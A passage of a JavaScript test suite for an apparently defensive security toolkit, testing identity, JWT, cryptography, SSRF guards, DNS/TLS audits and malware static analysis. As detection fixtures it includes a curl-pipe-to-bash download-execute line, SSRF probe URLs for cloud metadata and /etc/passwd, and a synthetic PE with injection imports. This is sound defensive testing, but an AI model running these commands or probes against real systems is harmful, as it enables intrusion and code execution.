  const afterLock = await lockStore.login("boss",
    "boss long password", { nowMs: t0 + 16 * 60000 });
  check("identity: login works after lockout expires",
    Boolean(afterLock.token));

  // Devices + API keys
  const device = idStore.registerDevice(mfaLogin.token, "Redmi 14C",
    [{ name: "app-version", value: "2.0.0", kind: "verified" },
     { name: "webauthn-api", value: "false", kind: "heuristic" }],
    mfaTime + 200000);
  check("identity: device signals labelled verified vs heuristic",
    device.signals[0].kind === "verified"
    && device.signals[1].kind === "heuristic");
  const apiKey = idStore.createApiKey(mfaLogin.token,
    { label: "local api", scopes: ["case-1"], expiresDays: 30 },
    mfaTime + 200000);
  check("identity: API key shown once, stored hashed",
    apiKey.key.startsWith("spk_")
    && !idStore.serialize().includes(apiKey.key));
  check("identity: API key verifies with scope",
    idStore.verifyApiKey(apiKey.key, "case-1",
      mfaTime + 201000) !== null);
  check("identity: API key denied for wrong scope",
    idStore.verifyApiKey(apiKey.key, "case-2",
      mfaTime + 201000) === null);
  const rotatedKey = idStore.rotateApiKey(mfaLogin.token,
    apiKey.record.id, mfaTime + 202000);
  check("identity: API key rotation revokes old key",
    idStore.verifyApiKey(apiKey.key, "case-1",
      mfaTime + 203000) === null
    && idStore.verifyApiKey(rotatedKey.key, "case-1",
      mfaTime + 203000) !== null);
  idStore.revokeApiKey(mfaLogin.token, rotatedKey.record.id,
    mfaTime + 204000);
  check("identity: revoked API key rejected",
    idStore.verifyApiKey(rotatedKey.key, "case-1",
      mfaTime + 205000) === null);

  // JWT claim validation (Phase 17 reuse)
  const b64url = (obj) => Buffer.from(JSON.stringify(obj))
    .toString("base64url");
  const jwtHeader = b64url({ alg: "HS256", typ: "JWT" });
  const jwtPayload = b64url({ sub: "analyst1", iss: "safephone",
    aud: "api", exp: 2000000000 });
  const jwtKey = await crypto.subtle.importKey("raw",
    new TextEncoder().encode("test-secret"),
    { name: "HMAC", hash: "SHA-256" }, false, ["sign"]);
  const jwtSig = Buffer.from(await crypto.subtle.sign("HMAC",
    jwtKey, new TextEncoder().encode(`${jwtHeader}.${jwtPayload}`)))
    .toString("base64url");
  const jwt = `${jwtHeader}.${jwtPayload}.${jwtSig}`;
  const jwtOk = await validateJwtClaims(jwt,
    { issuer: "safephone", audience: "api", secret: "test-secret",
      nowSeconds: 1900000000 });
  check("identity: JWT valid with iss/aud/exp/signature",
    jwtOk.valid && jwtOk.signatureVerified);
  const jwtBad = await validateJwtClaims(jwt,
    { issuer: "other", audience: "api", secret: "wrong",
      nowSeconds: 1900000000 });
  check("identity: JWT issuer/signature mismatch rejected",
    !jwtBad.valid && jwtBad.errors.length >= 2);
  const jwtExpired = await validateJwtClaims(jwt,
    { nowSeconds: 2100000000 });
  check("identity: expired JWT rejected", !jwtExpired.valid);
  const jwtNone = await validateJwtClaims(
    `${b64url({ alg: "none" })}.${jwtPayload}.`,
    { nowSeconds: 1900000000 });
  check("identity: alg=none JWT rejected", !jwtNone.valid);

  // Auth events + reports carry no secrets
  const events = idStore.drainAuthEvents();
  check("identity: auth events emitted for SOC",
    events.some((e) => e.type === "login-success")
    && events.some((e) => e.type === "mfa-enrolled"));
  const reportJson = JSON.stringify(identityReportData(idStore));
  const reportMd = identityReportMarkdown(idStore);
  check("identity: reports contain no secrets",
    !reportJson.includes("correct horse")
    && !reportJson.includes(login.token)
    && !reportMd.includes("analyst long")
    && reportMd.includes("Limitations"));
  check("identity: serialize round-trip keeps MFA state",
    IdentityStore.deserialize(idStore.serialize(),
      { iterations: 1000 }).user("analyst1").mfaEnabled === true);
  check("identity: corrupt storage -> disabled empty store",
    IdentityStore.deserialize("{broken").enabled === false);
}



/* Phase 26 cryptography & PQC readiness */
{
  const asyncThrows = async (name, fn) => {
    try { await fn(); check(name, false); } catch { check(name, true); }
  };
  // FIPS 180-4 vectors
  check("crypto: SHA-256 FIPS vector",
    await hashText("SHA-256", "abc")
      === "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
  check("crypto: SHA-512 FIPS vector",
    (await hashText("SHA-512", "abc")).startsWith("ddaf35a193617aba"));
  // RFC 5869 HKDF-SHA256 test case 1
  const okm = await hkdfBytes({
    ikm: new Uint8Array(22).fill(0x0b),
    salt: hexToBytes("000102030405060708090a0b0c"),
    info: hexToBytes("f0f1f2f3f4f5f6f7f8f9"),
    length: 42,
  });
  check("crypto: HKDF RFC 5869 vector",
    bytesToHex(okm) === "3cb25f25faacd57a90434f64d0362f2a2d2d0a90cf1a5a4c5db02d56ecc4c5bf34007208d5b887185865");
  // NIST AES-256-GCM known-answer (zero key/IV/plaintext block)
  const zeroKey = await crypto.subtle.importKey("raw",
    new Uint8Array(32), "AES-GCM", false, ["encrypt"]);
  const kat = new Uint8Array(await crypto.subtle.encrypt(
    { name: "AES-GCM", iv: new Uint8Array(12) }, zeroKey,
    new Uint8Array(16)));
  check("crypto: AES-256-GCM NIST known-answer",
    bytesToHex(kat) === "cea7403d4d606b6e074ec5d3baf39d18d0d1c8a799996bf0265b98b5d48ab919");
  // Envelope round-trip, nonce uniqueness, tamper, downgrade
  const aesKey = await generateAesKey();
  const env1 = await aesGcmEncrypt(aesKey, "k1", "hello safephone");
  const env2 = await aesGcmEncrypt(aesKey, "k1", "hello safephone");
  check("crypto: envelope round-trip",
    await aesGcmDecrypt(aesKey, parseEnvelope(JSON.stringify(env1)))
      === "hello safephone");
  check("crypto: nonce unique per message", env1.nonce !== env2.nonce
    && env1.ciphertext !== env2.ciphertext);
  const tampered = { ...env1,
    ciphertext: Buffer.from("x".repeat(40)).toString("base64") };
  await asyncThrows("crypto: tampered ciphertext rejected cleanly",
    () => aesGcmDecrypt(aesKey, tampered));
  const aadEnv = await aesGcmEncrypt(aesKey, "k1", "bound",
    { aad: "case-1" });
  await asyncThrows("crypto: AAD mismatch rejected",
    () => aesGcmDecrypt(aesKey, { ...aadEnv, aad: "case-2" }));
  throws("crypto: weak algorithm envelope rejected (downgrade)",
    () => parseEnvelope(JSON.stringify({ ...env1, alg: "AES-ECB" })));
  throws("crypto: unknown envelope version rejected",
    () => parseEnvelope(JSON.stringify({ ...env1, version: 99 })));
  throws("crypto: malformed envelope rejected",
    () => parseEnvelope("{broken"));
  // Password encryption
  const pwEnv = await passwordEncrypt(
    "correct horse battery", "secret text", { iterations: 100000 });
  check("crypto: password envelope round-trip",
    await passwordDecrypt("correct horse battery", pwEnv)
      === "secret text");
  await asyncThrows("crypto: wrong password rejected",
    () => passwordDecrypt("wrong horse battery!", pwEnv));
  await asyncThrows("crypto: weak PBKDF2 envelope refused",
    () => passwordDecrypt("correct horse battery",
      { ...pwEnv, kdf: { ...pwEnv.kdf, iterations: 1000 } }));
  await asyncThrows("crypto: short password refused",
    () => passwordEncrypt("short", "x"));
  const derived1 = await pbkdf2Bytes({ password: "pw",
    salt: hexToBytes("00112233445566778899aabbccddeeff"),
    iterations: 100000 });
  const derived2 = await pbkdf2Bytes({ password: "pw",
    salt: hexToBytes("00112233445566778899aabbccddeeff"),
    iterations: 100000 });
  check("crypto: PBKDF2 deterministic for same params",
    bytesToHex(derived1) === bytesToHex(derived2)
    && derived1.length === 32);
  // ECDSA sign/verify + invalid signature
  const pair = await generateEcdsaKeyPair();
  const sig = await signText(pair, "manifest payload");
  check("crypto: ECDSA P-256 sign/verify",
    await verifyTextWithSpki({ algorithm: pair.algorithm,
      publicKeySpki: pair.publicKeySpki, signature: sig,
      text: "manifest payload" }));
  check("crypto: ECDSA invalid signature rejected",
    !(await verifyTextWithSpki({ algorithm: pair.algorithm,
      publicKeySpki: pair.publicKeySpki, signature: sig,
      text: "tampered payload" })));
  check("crypto: private key non-extractable",
    pair.privateKey.extractable === false);
  // Ed25519 capability path (honest either way)
  const caps = await cryptoCapabilities();
  check("crypto: capabilities reported honestly",
    caps.webCrypto === true && typeof caps.ed25519 === "boolean");
  if (await ed25519Supported()) {
    const store0 = new CryptoKeyStore();
    const ed = await store0.generateSigningKey("ed",
      { algorithm: "Ed25519" });
    const edSig = await store0.signWithKey(ed.id, "payload");
    check("crypto: Ed25519 sign/verify where supported",
      await verifyTextWithSpki({ algorithm: "Ed25519",
        publicKeySpki: ed.publicKeySpki, signature: edSig,
        text: "payload" }));
  } else {
    check("crypto: Ed25519 unsupported stated, not faked", true);
  }
  // Key lifecycle
  const store = new CryptoKeyStore();
  const enc = await store.generateEncryptionKey("evidence");
  const sealed = await store.encryptWithKey(enc.id, "case notes");
  check("crypto: keystore encrypt/decrypt",
    await store.decryptWithKey(enc.id, sealed) === "case notes");
  const rotated = await store.rotateKey(enc.id);
  check("crypto: rotation creates new version",
    rotated.version === 2 && rotated.id !== enc.id
    && store.record(enc.id).status === "rotated");
  check("crypto: rotated key still decrypts old data",
    await store.decryptWithKey(enc.id, sealed) === "case notes");
  await asyncThrows("crypto: rotated key cannot encrypt",
    () => store.encryptWithKey(enc.id, "new"));
  store.revokeKey(rotated.id);
  await asyncThrows("crypto: revoked key blocked",
    () => store.encryptWithKey(rotated.id, "new"));
  const expired = await store.generateEncryptionKey("old",
    { expiresAt: new Date(Date.now() - 1000).toISOString() });
  await asyncThrows("crypto: expired key cannot encrypt",
    () => store.encryptWithKey(expired.id, "new"));
  check("crypto: registry audit flags expired key",
    auditKeyRegistry(store).some((f) => f.ruleId === "CRY-021"));
  store.deleteKey(expired.id);
  throws("crypto: deleted key gone", () => store.record(expired.id));
  throws("crypto: private key export refused",
    () => store.exportPrivateKey(enc.id));
  check("crypto: metadata serialization has no key material",
    !store.serializeMetadata().includes("privateKey")
    && store.serializeMetadata().includes(enc.id));
  check("crypto: session storage mode stated when no IndexedDB",
    store.summary().storageMode === "session");
  // Signed evidence + release manifests, trust separation
  const signer = await store.generateSigningKey("release");
  const evidence = JSON.stringify({ product: "SafePhone BD",
    kind: "hash-manifest", version: "2.0.0", caseId: "case-1",
    entries: [{ evidenceId: "ev-1", sha256: "a".repeat(64) }] });
  const signedEvidence = await signEvidenceManifest(
    store, signer.id, evidence);
  const verdict = await verifySignedManifest(signedEvidence, store);
  check("crypto: evidence manifest valid and trusted",
    verdict.mathematicallyValid && verdict.keyTrusted);
  const tamperedManifest = JSON.parse(JSON.stringify(signedEvidence));
  tamperedManifest.manifest.entries[0].sha256 = "b".repeat(64);
  check("crypto: tampered evidence manifest detected",
    !(await verifySignedManifest(tamperedManifest, store))
      .mathematicallyValid);
  store.setTrusted(signer.id, false);
  const untrusted = await verifySignedManifest(signedEvidence, store);
  check("crypto: valid signature from untrusted key not trusted",
    untrusted.mathematicallyValid && !untrusted.keyTrusted);
  store.setTrusted(signer.id, true);
  const sums = `${"a".repeat(64)}  SafePhoneBD-v2.0.0-project.zip\n`
    + `${"b".repeat(64)} *web-preview.html\n`;
  check("crypto: SHA256SUMS parsed", parseSha256Sums(sums).length === 2);
  throws("crypto: malformed SHA256SUMS rejected",
    () => parseSha256Sums("not-a-hash  file.zip"));
  const signedRelease = await signReleaseManifest(
    store, signer.id, sums);
  check("crypto: release manifest signed and verified",
    (await verifySignedManifest(signedRelease, store))
      .mathematicallyValid);
  await asyncThrows("crypto: wrong-kind evidence manifest refused",
    () => signEvidenceManifest(store, signer.id,
      JSON.stringify({ kind: "other" })));
  // Plugin signature verification (Phase 20 format)
  const pluginVerdict = await verifyPluginSignature({
    payload: "payload", publicKey: Buffer.alloc(32).toString("base64"),
    signature: Buffer.alloc(64).toString("base64"), store,
  });
  check("crypto: bogus plugin signature not valid/trusted",
    !pluginVerdict.mathematicallyValid && !pluginVerdict.keyTrusted);
  // Policy + audit engine
  check("crypto: policy blocks MD5/DES/RC4/ECB",
    ["MD5", "DES", "RC4", "AES-ECB"].every(
      (a) => algorithmStatus(a) === "blocked"));
  check("crypto: ChaCha/Argon2/PQC honestly not-implemented",
    ["ChaCha20-Poly1305", "Argon2id", "ML-KEM", "ML-DSA", "SLH-DSA"]
      .every((a) => algorithmStatus(a) === "not-implemented"));
  check("crypto: policy registry complete",
    ALGORITHM_POLICY.length >= 18);
  const audit = auditCryptoCode([
    "const h = createHash('md5');",
    "const x = Math.random();",
    "const api_key = 'supersecretvalue123';",
    "pbkdf2(password, salt, 1000)",
    "rejectUnauthorized: false",
    "const c = createCipheriv('aes-256-ecb', k, null);",
  ].join("\n"));
  check("crypto: audit finds weak crypto rules",
    ["CRY-001", "CRY-006", "CRY-007", "CRY-009", "CRY-012", "CRY-005"]
      .every((id) => audit.some((f) => f.ruleId === id)));
  check("crypto: audit evidence redacts secrets",
    !JSON.stringify(audit).includes("supersecretvalue123"));
  check("crypto: clean code has no audit findings",
    auditCryptoCode("const h = await crypto.subtle.digest('SHA-256', d);")
      .length === 0);
  // PQC readiness data
  check("crypto: PQC readiness covers FIPS 203/204/205",
    PQC_READINESS.length === 3
    && PQC_READINESS.every((p) => p.status === "not-implemented")
    && PQC_READINESS[0].parameterSets[1].publicKeyBytes === 1184);
  // Benchmarks measured, report clean
  const bench = await benchmarkCrypto();
  check("crypto: benchmarks measured on host",
    bench.length >= 7 && bench.every((b) => b.milliseconds >= 0));
  const reportJson = JSON.stringify(cryptoReportData(store));
  check("crypto: report has no secrets, states not quantum-safe",
    reportJson.includes("not quantum-safe")
    && cryptoReportMarkdown(store).includes("Limitations"));
  check("crypto: canonical JSON is key-order independent",
    canonicalJson({ b: 1, a: { d: 2, c: 3 } })
      === canonicalJson({ a: { c: 3, d: 2 }, b: 1 }));
}


/* Phase 27 network defense */
{
  const netIds = (list) => list.map((f) => f.id);
  // SSRF guards
  check("net: metadata IP blocked",
    !checkTargetSafety("http://169.254.169.254/latest/meta-data").allowed
    && classifyIpv4("169.254.169.254") === "metadata");
  check("net: private/loopback/link-local blocked",
    ["http://127.0.0.1/admin", "http://10.0.0.5/", "http://192.168.1.1/",
     "http://172.16.0.9/", "http://[::1]/", "http://[fe80::1]/",
     "http://localhost:8080/", "http://printer.local/"]
      .every((u) => !checkTargetSafety(u).allowed));
  check("net: encoded IP blocked",
    isEncodedIpv4("2130706433") && isEncodedIpv4("0x7f000001")
    && !checkTargetSafety("http://2130706433/").allowed
    && !checkTargetSafety("http://0177.0.0.1/").allowed);
  check("net: credentials and bad scheme blocked",
    !checkTargetSafety("https://user:pass@example.com/").allowed
    && !checkTargetSafety("file:///etc/passwd").allowed
    && !checkTargetSafety("gopher://example.com/").allowed);
  check("net: public domain and IP allowed",
    checkTargetSafety("https://example.com/path").allowed
    && checkTargetSafety("https://8.8.8.8/").allowed
    && classifyIpv6("2606:4700:4700::1111") === "public");
  check("net: redirect chain validation",
    validateRedirectChain(["https://example.com/a", "https://example.com/b"],
      ["example.com"]).ok
    && !validateRedirectChain(["https://example.com/a",
      "http://169.254.169.254/"], ["example.com"]).ok
    && !validateRedirectChain(["https://example.com/a",
      "https://evil.example.net/"], ["example.com"]).ok);
  check("net: hostname wildcard rules",
    hostnameMatches("*.example.com", "www.example.com")
    && !hostnameMatches("*.example.com", "a.b.example.com")
    && !hostnameMatches("*.example.com", "example.com")
    && hostnameMatches("example.com", "EXAMPLE.com."));

  // Assets + import + risk + segmentation
  const store = new NetworkStore();
  const web = store.addAsset({ host: "shop.example.com", owner: "MD",
    exposure: "internet", environment: "production",
    services: ["https", "telnet"], zone: "main" });
  store.addAsset({ host: "db.internal.example.com", exposure: "internal",
    environment: "production", services: ["postgres"], zone: "main" });
  throws("net: duplicate asset rejected",
    () => store.addAsset({ host: "shop.example.com" }));
  const imp = store.importAssets(JSON.stringify([
    { host: "api.example.com", exposure: "internet" },
    { host: "" }, { nope: true },
  ]));
  check("net: JSON import counts malformed", imp.added === 1 && imp.skipped === 2);
  const impCsv = store.importAssets(
    "host,owner,exposure,services\nblog.example.com,MD,internet,https;ssh\n");
  check("net: CSV import works", impCsv.added === 1);
  throws("net: oversized import rejected",
    () => store.importAssets("x".repeat(600 * 1024)));
  const risk = store.assetRisk(web);
  check("net: asset risk from exposure/services",
    risk.score >= 20 && risk.factors.some((f) => f.includes("telnet")));
  check("net: segmentation recommends separation",
    segmentationRecommendations(store)
      .some((r) => r.includes("mixes internet-exposed")));
  check("net: passive checklist generated",
    passiveChecklist(web).length >= 5);

  // Authorization + assessment target
  check("net: target without authorization blocked",
    !store.checkAssessmentTarget("https://shop.example.com/").allowed);
  store.addAuthorization({ target: "example.com", authorizedBy: "Owner MD",
    scope: "passive assessment" });
  check("net: authorized public target allowed",
    store.checkAssessmentTarget("https://shop.example.com/").allowed);
  check("net: authorization never overrides metadata block",
    !store.checkAssessmentTarget("http://169.254.169.254/").allowed);
  const expiredStore = new NetworkStore();
  expiredStore.addAuthorization({ target: "example.com",
    authorizedBy: "Owner", expiresAt: "2020-01-01T00:00:00Z" });
  check("net: expired authorization blocked",
    !expiredStore.checkAssessmentTarget("https://example.com/").allowed);

  // DNS analysis
  const zoneText = [
    "@ 3600 IN NS ns1.example.com.",
    "www 300 IN CNAME old-app.herokuapp.com.",
    "* 300 IN A 203.0.113.10",
    "internal 300 IN A 192.168.1.50",
    "@ 30 IN MX 10 mail.example.com.",
    '@ 3600 IN TXT "v=spf1 +all"',
  ].join("\n");
  const parsed = parseDnsRecords(zoneText);
  check("net: zone records parsed", parsed.records.length === 6
    && parsed.malformed === 0);
  const zone = analyzeDnsZone(parsed.records, "example.com");
  check("net: DNS rules fire",
    ["NET-DNS-002", "NET-DNS-003", "NET-DNS-006", "NET-DNS-007",
     "NET-DNS-008", "NET-DNS-010", "NET-DNS-011", "NET-DNS-013"]
      .every((id) => netIds(zone.findings).includes(id)));
  check("net: DNSSEC absence labelled not validated",
    zone.details.dnssecValidated === "false");
  const goodZone = analyzeDnsZone(parseDnsRecords([
    "@ 3600 IN NS ns1.example.com.",
    "@ 3600 IN NS ns2.example.com.",
    '@ 3600 IN TXT "v=spf1 include:_spf.example.com -all"',
    '_dmarc 3600 IN TXT "v=DMARC1; p=reject; rua=mailto:d@example.com"',
    'sel._domainkey 3600 IN TXT "v=DKIM1; p=MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQC7"',
    '@ 3600 IN CAA 0 issue "letsencrypt.org"',
    "@ 3600 IN DS 12345 13 2 ABCDEF",
    "@ 3600 IN MX 10 mail.example.com.",
  ].join("\n")).records, "example.com");
  check("net: good zone has no DNS findings", goodZone.findings.length === 0);
  check("net: DS presence is not validation",
    goodZone.details.dnssec === "records-present-not-validated"
    && goodZone.details.dnssecValidated === "false");
  const jsonDns = parseDnsRecords(JSON.stringify([
    { name: "@", type: "A", ttl: 300, value: "203.0.113.5" },
    { name: "@", type: "BOGUS", value: "x" },
  ]));
  check("net: JSON DNS import counts malformed",
    jsonDns.records.length === 1 && jsonDns.malformed === 1);
  check("net: resolver config analysis",
    netIds(analyzeResolverConfig("nameserver 192.168.1.1\n"))
      .includes("NET-DNS-020")
    && analyzeResolverConfig(
      "doh https://cloudflare-dns.com/dns-query").length === 0
    && RESOLVER_TABLE.length >= 4);

  // TLS certificates (real openssl fixtures)
  const pemWild = readFileSync(
    new URL("./test-fixtures/cert-wildcard.pem", import.meta.url), "utf8");
  const pemChain = readFileSync(
    new URL("./test-fixtures/cert-chain.pem", import.meta.url), "utf8");
  const pemLeaf = readFileSync(
    new URL("./test-fixtures/cert-leaf.pem", import.meta.url), "utf8");
  check("net: PEM chain parsed", parsePemChain(pemChain).length === 2);
  const tlsOk = analyzeTlsCertificates(pemChain, "shop.example.com");
  check("net: linked chain, hostname matches",
    tlsOk.details.chainState === "supplied-chain-linked"
    && !netIds(tlsOk.findings).includes("NET-TLS-004")
    && tlsOk.details.ctChecked === "false"
    && tlsOk.details.revocationChecked === "false");
  const tlsWrongHost = analyzeTlsCertificates(pemChain, "other.example.com");
  check("net: hostname mismatch flagged",
    netIds(tlsWrongHost.findings).includes("NET-TLS-004"));
  const tlsWild = analyzeTlsCertificates(pemWild, "www.example.com");
  check("net: wildcard SAN matches one label",
    !netIds(tlsWild.findings).includes("NET-TLS-004"));
  const tlsWildDeep = analyzeTlsCertificates(pemWild, "a.b.example.com");
  check("net: wildcard does not match two labels",
    netIds(tlsWildDeep.findings).includes("NET-TLS-004"));
  const tlsLeafOnly = analyzeTlsCertificates(pemLeaf, "shop.example.com");
  check("net: missing intermediate indicator",
    netIds(tlsLeafOnly.findings).includes("NET-TLS-011"));
  const tlsExpired = analyzeTlsCertificates(pemChain, "shop.example.com",
    new Date(Date.now() + 400 * 86400000));
  check("net: expired leaf flagged",
    netIds(tlsExpired.findings).includes("NET-TLS-001"));
  const tlsWeak = analyzeTlsCertificates(pem1024, "weak.example.com");
  check("net: weak RSA and self-signed flagged",
    ["NET-TLS-005", "NET-TLS-007", "NET-TLS-008"]
      .every((id) => netIds(tlsWeak.findings).includes(id)));
  throws("net: private key refused in TLS input",
    () => analyzeTlsCertificates(
      "-----BEGIN PRIVATE KEY-----\nAAAA\n-----END PRIVATE KEY-----"));

  // TLS config
  const tlsCfg = analyzeTlsConfig([
    "ssl_protocols TLSv1 TLSv1.1 TLSv1.2;",
    "ssl_ciphers RC4-SHA:DES-CBC3-SHA:HIGH;",
    "const agent = new https.Agent({ rejectUnauthorized: false });",
  ].join("\n"));
  check("net: TLS config rules fire",
    ["NET-TLS-102", "NET-TLS-103", "NET-TLS-104"]
      .every((id) => netIds(tlsCfg).includes(id)));
  check("net: good TLS config clean",
    analyzeTlsConfig("ssl_protocols TLSv1.2 TLSv1.3;\n"
      + "add_header Strict-Transport-Security \"max-age=63072000\";\n"
      + "server { listen 443 ssl; }").length === 0);

  // Network config audit + redaction
  const cfg = analyzeNetworkConfig([
    "security=none",
    "wps_enabled=1",
    "admin_password=admin",
    "upnp=enabled",
    "remote_management=enabled",
    "snmp community public",
    "port_forward 3389 -> 192.168.1.20",
    "wpa_passphrase=short123",
    "telnet enabled port 23",
  ].join("\n"));
  check("net: config audit rules fire",
    ["NET-CFG-001", "NET-CFG-004", "NET-CFG-005", "NET-CFG-006",
     "NET-CFG-009", "NET-CFG-010", "NET-CFG-012", "NET-CFG-013",
     "NET-CFG-015"].every((id) => netIds(cfg).includes(id)));
  check("net: config evidence redacts secrets",
    !JSON.stringify(cfg).includes("short123")
    && cfg.every((f) => typeof f.line === "number"));
  check("net: clean config has no findings",
    analyzeNetworkConfig("security=wpa3\nwps=disabled\nupnp=disabled\n"
      + "wpa_passphrase=a-very-long-passphrase-2026").length === 0);

  // Policy simulation
  const simDeny = simulateNetworkPolicy({ role: "readonly",
    action: "evidence.export", resourceSensitivity: "high",
    deviceTrust: "verified", sessionAgeMinutes: 1, mfaVerified: true,
    zone: "trusted", assetExposure: "internal" });
  check("net: policy deny by default for role", simDeny.decision === "deny");
  const simDevice = simulateNetworkPolicy({ role: "analyst",
    action: "evidence.access", resourceSensitivity: "critical",
    deviceTrust: "unknown", sessionAgeMinutes: 1, mfaVerified: true,
    zone: "trusted", assetExposure: "internal" });
  check("net: policy denies unknown device for sensitive",
    simDevice.decision === "deny");
  const simStepUp = simulateNetworkPolicy({ role: "analyst",
    action: "evidence.access", resourceSensitivity: "high",
    deviceTrust: "known", sessionAgeMinutes: 30, mfaVerified: false,
    zone: "trusted", assetExposure: "internal" });
  check("net: policy step-up for stale session",
    simStepUp.decision === "step-up" && simStepUp.simulationOnly === true);
  const simAllow = simulateNetworkPolicy({ role: "analyst",
    action: "evidence.access", resourceSensitivity: "high",
    deviceTrust: "verified", sessionAgeMinutes: 2, mfaVerified: true,
    zone: "trusted", assetExposure: "internal" });
  check("net: policy allows satisfied checks", simAllow.decision === "allow");

  // SOC integration shape + reports + privacy
  store.recordFindings(zone.findings);
  const socEvents = netFindingsToSocEvents(zone.findings, "example.com");
  check("net: SOC event shape valid",
    socEvents.length === zone.findings.length
    && socEvents.every((e) => e.sourceModule === "network-defense"
      && socValidateEventInput(e).ok));
  const result = netFindingsToResult("web-network-dns", "example.com",
    zone.findings, zone.details);
  check("net: unified result schema",
    result.schemaVersion === "1.0.0"
    && result.findings.every((f) => f.ruleId?.startsWith("NET-")));
  const reportJson = JSON.stringify(networkReportData(store));
  check("net: report has limitations, no secrets",
    reportJson.includes("cannot discover LAN")
    && networkReportMarkdown(store).includes("Limitations")
    && NETWORK_LIMITATIONS.length >= 6);
  const netSrc = readFileSync(
    new URL("./src/network.ts", import.meta.url), "utf8");
  check("net: offline module makes no network calls",
    !/fetch\(|XMLHttpRequest|WebSocket|navigator\.sendBeacon/.test(netSrc));
}



/* ---- Phase 28: malware static analysis & threat hunting ---- */
{
  const enc = new TextEncoder();
  const benignText = enc.encode("hello world\nthis is a benign note\n");
  const benign = await analyzeMalwareFile("note.txt", benignText);
  check("mal: benign text is CLEAN with real hashes",
    benign.classification.classification === "CLEAN" &&
    benign.sha256 === sha256Bytes(benignText) &&
    benign.sha512 === sha512Bytes(benignText) &&
    benign.findings.length === 0);
  check("mal: no intel imported status honest",
    benign.intel.status === "no-intel-imported");

  const benignScript = await analyzeMalwareFile("hello.sh",
    enc.encode("#!/bin/bash\necho hello\nexit 0\n"));
  check("mal: benign shell script stays CLEAN (FP fixture)",
    benignScript.format.format === "Shell script" &&
    benignScript.classification.classification === "CLEAN");

  const dlScript = await analyzeMalwareFile("update.sh",
    enc.encode("#!/bin/bash\ncurl -s https://example.invalid/x.sh | bash\n"));
  check("mal: download-execute script SUSPICIOUS not MALICIOUS",
    dlScript.findings.some((f) => f.id === "MAL-022") &&
    dlScript.classification.classification === "SUSPICIOUS");

  const unknownBin = await analyzeMalwareFile("blob.bin",
    new Uint8Array([0, 1, 2, 3, 250, 251, 0, 9, 8, 7, 0, 0, 13, 200, 201]));
  check("mal: unknown binary is UNKNOWN never CLEAN",
    unknownBin.classification.classification === "UNKNOWN" &&
    unknownBin.format.supported === false);

  const emptyFile = await analyzeMalwareFile("empty.txt", new Uint8Array(0));
  check("mal: empty file UNKNOWN",
    emptyFile.classification.classification === "UNKNOWN");

  // Format detection by magic, extension mismatch
  const elfHead = new Uint8Array(64);
  elfHead.set([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1]);
  const mismatch = detectMalwareFormat("invoice.pdf", elfHead);
  check("mal: magic beats extension + mismatch flagged",
    mismatch.format === "ELF" && mismatch.extensionMismatch === true);
  const mismatchAnalysis = await analyzeMalwareFile("invoice.pdf", elfHead);
  check("mal: mismatch finding MAL-002",
    mismatchAnalysis.findings.some((f) => f.id === "MAL-002"));

  // Strings + IOC extraction with offsets
  const strData = enc.encode("xx https://evil.example.com/payload and 185.220.101.4 yy");
  const strings = extractStrings(strData);
  check("mal: strings extracted with categories",
    strings.some((s) => s.categories.includes("url")) &&
    strings.some((s) => s.categories.includes("ip")));

  // Embedded executable in a text container
  const embeddedData = new Uint8Array(300);
  embeddedData.set(enc.encode("document text here padding padding"), 0);
  embeddedData.set([0x7f, 0x45, 0x4c, 0x46, 2, 1], 200);
  const embeddedAnalysis = await analyzeMalwareFile("doc.txt", embeddedData);
  check("mal: embedded ELF detected with offset",
    embeddedAnalysis.findings.some((f) => f.id === "MAL-001" && f.offset === 200));

  // DEX header
  const dex = new Uint8Array(512);
  dex.set(enc.encode("dex\n035\0"), 0);
  const dexView = new DataView(dex.buffer);
  dexView.setUint32(32, 512, true);
  dexView.setUint32(36, 0x70, true);
  dexView.setUint32(40, 0x12345678, true);
  dexView.setUint32(56, 10, true); dexView.setUint32(60, 0x70, true);
  dexView.setUint32(88, 5, true); dexView.setUint32(92, 0x98, true);
  dexView.setUint32(96, 3, true); dexView.setUint32(100, 0xc0, true);
  const dexInfo = parseDexHeader(dex);
  check("mal: DEX header parsed",
    dexInfo.version === "035" && dexInfo.stringIds === 10 &&
    dexInfo.methodIds === 5 && dexInfo.classDefs === 3 &&
    dexInfo.malformed.length === 0);
  const badDex = new Uint8Array(dex);
  new DataView(badDex.buffer).setUint32(60, 999999, true);
  check("mal: malformed DEX section flagged, no crash",
    parseDexHeader(badDex).malformed.length > 0);
  check("mal: truncated DEX returns null",
    parseDexHeader(enc.encode("dex\n035\0")) === null);

  // PE fixture: W+X section, injection imports, future timestamp, overlay
  const pe = new Uint8Array(0x800 + 8192);
  const pv = new DataView(pe.buffer);
  pe.set([0x4d, 0x5a], 0);
  pv.setUint32(0x3c, 0x80, true);
  pv.setUint32(0x80, 0x00004550, true);
  pv.setUint16(0x84, 0x8664, true);
  pv.setUint16(0x86, 1, true);
  pv.setUint32(0x88, Math.floor(Date.now() / 1000) + 365 * 24 * 3600, true);
  pv.setUint16(0x94, 240, true);
  pv.setUint16(0x96, 0x0002, true);
  const opt = 0x98;
  pv.setUint16(opt, 0x20b, true);
  pv.setUint32(opt + 108, 16, true);
  pv.setUint32(opt + 112 + 8, 0x1000, true); // import dir RVA
  pv.setUint32(opt + 112 + 12, 40, true);
  const sec = opt + 240;
  pe.set(enc.encode(".text\0\0\0"), sec);
  pv.setUint32(sec + 8, 0x400, true);
  pv.setUint32(sec + 12, 0x1000, true);
  pv.setUint32(sec + 16, 0x400, true);
  pv.setUint32(sec + 20, 0x400, true);
  pv.setUint32(sec + 36, 0x60000020 | 0x80000000, true);
  // import descriptor at file 0x400 (RVA 0x1000)
  pv.setUint32(0x400, 0x1028, true);
  pv.setUint32(0x40c, 0x1060, true);
  pv.setUint32(0x410, 0x1028, true);
  pe.set(enc.encode("kernel32.dll\0"), 0x460);
  const fnNames = ["VirtualAlloc", "WriteProcessMemory", "CreateRemoteThread"];
  fnNames.forEach((fn, i) => {
    const nameOff = 0x480 + i * 0x20;
    pe.set(enc.encode(fn + "\0"), nameOff + 2);
    pv.setBigUint64(0x428 + i * 8, BigInt(0x1000 + (nameOff - 0x400)), true);
  });
  const peInfo = parsePeDetailed(pe);
  check("mal: PE imports/sections parsed",
    peInfo.importDlls.includes("kernel32.dll") &&
    fnNames.every((fn) => peInfo.imports.includes(fn)) &&
